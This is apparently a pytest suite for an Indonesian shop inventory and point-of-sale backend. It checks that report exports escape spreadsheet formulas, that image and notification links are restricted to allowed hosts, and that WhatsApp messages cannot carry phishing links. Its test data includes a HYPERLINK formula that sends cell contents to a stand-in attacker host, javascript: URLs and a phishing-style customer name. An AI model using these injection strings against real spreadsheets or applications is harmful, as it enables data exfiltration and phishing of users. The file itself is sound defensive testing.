"""Batas isian, unduhan yang aman dibuka di Excel, tautan, dan pesan WhatsApp (SPEC 4.6, 4.8, T12-08)."""
import csv
import io
from datetime import timedelta

import pytest
from openpyxl import load_workbook

from core.config import settings
from core.rate_limit import limiter
from domains.inventory.models import Product, StockMovement
from domains.inventory.schemas import ProductCreate
from domains.queue import messages
from domains.queue.models import NOTED, PENDING, QueueMessage
from domains.reporting import service as reporting_service
from tests.domains.test_queue_messages import db_session, shop  # noqa: F401  (fixture)
from tests.domains.test_queue_messages import PHONE
from tests.factories import add_branch

FORMULA = '=HYPERLINK("https://jahat.example/?d="&C2,"Bukti")'
PRODUCT = {"sku": "KERTAS-1", "name": "Kertas", "category": "Kertas", "base_price": 1_000}


def _export(client, export_type, fmt, period="week"):
    limiter.reset()
    return client.post(
        "/reporting/export", json={"export_type": export_type, "period": period, "export_format": fmt}
    )


@pytest.fixture
def waste(admin_client, db_session):  # noqa: F811
    """Satu barang rusak dengan alasan berisi rumus dan karakter yang ditolak Excel."""
    add_branch(db_session, 1)
    created = admin_client.post(
        "/inventory/products", json={**PRODUCT, "initial_stocks": [{"store_nbr": 1, "quantity": 5}]}
    )
    assert created.status_code == 201, created.text
    inventory_id = db_session.query(StockMovement).first().inventory_id
    for reason in (FORMULA, "+62 812", "robek\x01 sedikit"):
        db_session.add(StockMovement(
            inventory_id=inventory_id, movement_type="WASTE", quantity=-1, stock_after=1, reason=reason,
        ))
    db_session.commit()
    return admin_client


# --- Unduhan laporan ---


def test_text_in_an_excel_report_never_becomes_a_formula(waste):
    sheet = load_workbook(io.BytesIO(_export(waste, "WASTAGE", "XLSX").content))["Report"]
    cells = {cell.value: cell.data_type for row in sheet.iter_rows() for cell in row}
    assert cells[FORMULA] == "s"
    assert "robek sedikit" in cells


def test_text_in_a_csv_report_never_starts_a_formula(waste):
    content = _export(waste, "WASTAGE", "CSV").content.decode("utf-8-sig")
    rows = list(csv.DictReader(io.StringIO(content)))
    assert {row["reason"] for row in rows} == {"'" + FORMULA, "'+62 812", "robek sedikit"}
    assert {row["quantity"] for row in rows} == {"-1"}, "angka minus tetap angka"


def test_a_report_with_too_many_rows_is_refused_before_it_is_built(waste, monkeypatch):
    monkeypatch.setattr(reporting_service, "MAX_EXPORT_ROWS", {fmt: 2 for fmt in reporting_service.MAX_EXPORT_ROWS})
    monkeypatch.setattr(reporting_service, "_rows_to_buffer", lambda *_: pytest.fail("berkasnya sempat dibuat"))
    refused = _export(waste, "WASTAGE", "CSV")
    assert (refused.status_code, refused.json()["detail"]["code"]) == (413, "LAPORAN_TERLALU_BESAR")


def test_only_one_report_is_built_at_a_time(waste, monkeypatch):
    monkeypatch.setattr(reporting_service, "EXPORT_WAIT_SECONDS", 0.01)
    with reporting_service.EXPORTING:
        busy = _export(waste, "WASTAGE", "CSV")
    assert (busy.status_code, busy.json()["detail"]["code"]) == (429, "LAPORAN_SIBUK")
    assert _export(waste, "WASTAGE", "CSV").status_code == 200


def test_reports_are_rate_limited(waste):
    limiter.reset()
    wanted = {"export_type": "WASTAGE", "period": "week", "export_format": "CSV"}
    answers = [waste.post("/reporting/export", json=wanted).status_code for _ in range(11)]
    assert answers == [200] * 10 + [429]


def test_a_stored_control_character_does_not_break_the_product_export(waste, db_session):  # noqa: F811
    db_session.query(Product).one().supplier = "PT Kertas\x01 Maju"
    db_session.commit()
    exported = waste.get("/inventory/products/export")
    assert exported.status_code == 200
    sheet = load_workbook(io.BytesIO(exported.content)).worksheets[0]
    values = {cell.value for row in sheet.iter_rows() for cell in row}
    assert "PT Kertas Maju" in values


# --- Isian barang dan cabang ---


@pytest.mark.parametrize("bad", [
    {"base_price": 1e308}, {"base_price": 1_000_000_001}, {"cost_price": 1e308}, {"name": "Kertas\x01A4"},
    {"supplier": "PT\x07"}, {"image_url": "https://jahat.example/a.png"}, {"image_url": "http://gambar.toko.id/a.png"},
    {"image_url": "javascript:alert(1)"}, {"image_url": "https://gambar.toko.id/" + "a" * 500},
])
def test_a_product_refuses_values_that_break_other_screens(admin_client, db_session, monkeypatch, bad):  # noqa: F811
    monkeypatch.setattr(settings, "IMAGE_HOSTS", "gambar.toko.id")
    assert admin_client.post("/inventory/products", json={**PRODUCT, **bad}).status_code == 422
    made = admin_client.post("/inventory/products", json=PRODUCT)
    assert made.status_code == 201, made.text
    changed = admin_client.put(f"/inventory/products/{made.json()['id']}", json=bad)
    assert changed.status_code == 422


def test_infinity_is_not_a_price():
    with pytest.raises(ValueError):
        ProductCreate(**{**PRODUCT, "base_price": float("inf")})


def test_a_product_image_from_an_allowed_host_is_kept(admin_client, monkeypatch):
    monkeypatch.setattr(settings, "IMAGE_HOSTS", "gambar.toko.id, cdn.toko.id")
    made = admin_client.post("/inventory/products", json={**PRODUCT, "image_url": "https://cdn.toko.id/a.png"})
    assert made.json()["image_url"] == "https://cdn.toko.id/a.png"


def test_a_branch_address_has_a_limit(admin_client):
    branch = {"store_nbr": 7, "branch_code": "B7", "name": "Cabang 7", "address": "a" * 301}
    assert admin_client.post("/branches", json=branch).status_code == 422


# --- Tautan notifikasi dan dokumentasi API ---


@pytest.mark.parametrize("link", [
    "https://jahat.example", "//jahat.example", "/\\jahat.example", " javascript:alert(1)", "javascript:alert(1)",
    "/profil\njavascript:x",
])
def test_a_notification_only_links_inside_the_app(admin_client, db_session, link):  # noqa: F811
    me = admin_client.get("/auth/me").json()["id"]
    body = {"recipient_id": me, "title": "Uji", "message": "Uji", "action_link": link}
    assert admin_client.post("/notifications/test-trigger", json=body).status_code == 422
    assert admin_client.post("/notifications/test-trigger", json={**body, "action_link": "/profil"}).status_code == 201


def test_test_notifications_and_api_docs_are_closed_on_a_server(admin_client, monkeypatch):
    assert settings.api_docs == {}
    me = admin_client.get("/auth/me").json()["id"]
    monkeypatch.setattr(settings, "APP_ENV", "production")
    body = {"recipient_id": me, "title": "Uji", "message": "Uji"}
    assert admin_client.post("/notifications/test-trigger", json=body).status_code == 404
    assert settings.api_docs == {"docs_url": None, "redoc_url": None, "openapi_url": None}


# --- WhatsApp ---


def test_the_customer_name_cannot_carry_a_link(shop):  # noqa: F811
    product_id = str(shop.db.query(Product.id).scalar())
    name = "Rina, akun\nAnda diblokir, buka https://evil.example/x atau www.evil.example"
    sold = shop.client.post("/transactions/", json={
        "store_nbr": 1, "payment_method": "QRIS", "queue": {"customer_name": name, "customer_phone": PHONE},
        "items": [{"product_id": product_id, "quantity": 1, "unit_price_at_time": 1, "version_at_transaction": 0,
                   "queued": True}],
    })
    assert sold.status_code == 201, sold.text
    shop.tick()
    text = shop.outbox[0][1]
    assert "\n" not in text
    for piece in ("://", "evil.example", "www.evil"):
        assert piece not in text
    assert len(text) < 260


def test_ordinary_names_stay_as_they_are():
    for name in ("Rina", "Bu Ani (kelas 5B)", "H. Ahmad", "D'Angelo-Putri", "Rina & Dodi"):
        assert messages.message_name(name) == name


def test_automatic_messages_have_a_daily_limit(shop, monkeypatch):  # noqa: F811
    """Di atas batasnya pesan hanya dicatat; pegawai masih bisa mengirimnya sendiri."""
    monkeypatch.setattr(messages, "MAX_PER_CASHIER", 2)
    for number in range(3):
        shop.order(phone=f"62812345678{number:02d}")
    statuses = [row.status for row in shop.db.query(QueueMessage).order_by(QueueMessage.at, QueueMessage.created_at)]
    assert sorted(statuses) == sorted([PENDING, PENDING, NOTED])

    shop.now += timedelta(days=1)
    shop.order(phone="6281234567899")
    assert shop.db.query(QueueMessage).filter_by(status=PENDING).count() == 3


def test_one_number_gets_only_a_few_messages_a_day(shop, monkeypatch):  # noqa: F811
    monkeypatch.setattr(messages, "MAX_PER_PHONE", 1)
    shop.order()
    shop.order()
    assert sorted(row.status for row in shop.db.query(QueueMessage)) == sorted([PENDING, NOTED])


def test_the_register_is_rate_limited(shop):  # noqa: F811
    limiter.reset()
    body = {"store_nbr": 1, "payment_method": "TUKAR", "items": [
        {"product_id": str(shop.db.query(Product.id).scalar()), "quantity": 1, "unit_price_at_time": 1,
         "version_at_transaction": 0},
    ]}
    answers = [shop.client.post("/transactions/", json=body).status_code for _ in range(61)]
    assert answers == [400] * 60 + [429]
